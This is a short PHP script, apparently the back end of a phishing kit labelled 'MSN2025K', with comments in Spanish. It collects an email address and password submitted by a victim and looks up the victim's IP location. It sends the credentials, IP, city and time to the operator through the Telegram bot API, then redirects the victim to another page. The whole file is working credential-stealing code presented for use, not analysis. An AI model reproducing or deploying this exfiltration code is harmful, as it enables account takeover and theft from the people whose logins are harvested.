<?php
@session_start();
ini_set("display_errors", 0);

$ip = $_SERVER['REMOTE_ADDR'];
$k1 = $_POST['af'] ?? '';
$k2 = $_POST['af2'] ?? '';

if (!empty($k1) && !empty($k2)) {
    // Obtener ubicación
    $detalles = @json_decode(file_get_contents("http://ipinfo.io/{$ip}/json"));
    $country = $detalles->country ?? 'Unknown';
    $city = $detalles->city ?? 'Unknown';

    // Zona horaria y hora actual
    date_default_timezone_set("America/Bogota"); // Cámbiala si estás en otro país
    $time = date("Y-m-d H:i:s");

    // Token y chat_id desde archivo externo
    include 'tlg.php'; // Aquí defines $token y $chat_id

    // Mensaje bonito en HTML
    $msg  = "🔐 <b>MSN2025K</b>\n";
    $msg .= "📧 <b>CorR:</b> <code>$k1</code>\n";
    $msg .= "🔑 <b>ClaV:</b> <code>$k2</code>\n\n";
    $msg .= "🌐 <b>IP:</b> <code>$ip</code>\n";
    $msg .= "📍 <b>Ubicación:</b> <b>$city</b>, <b>$country</b>\n";
    $msg .= "🕒 <b>Hora:</b> <i>$time</i>";

    // Enviar a Telegram
    file_get_contents("https://api.telegram.org/bot$token/sendMessage?" . http_build_query([
        'chat_id' => $chat_id,
        'text' => $msg,
        'parse_mode' => 'HTML'
    ]));

    // Redirección
    header("Location: index1111.html");
    exit;
}
?>
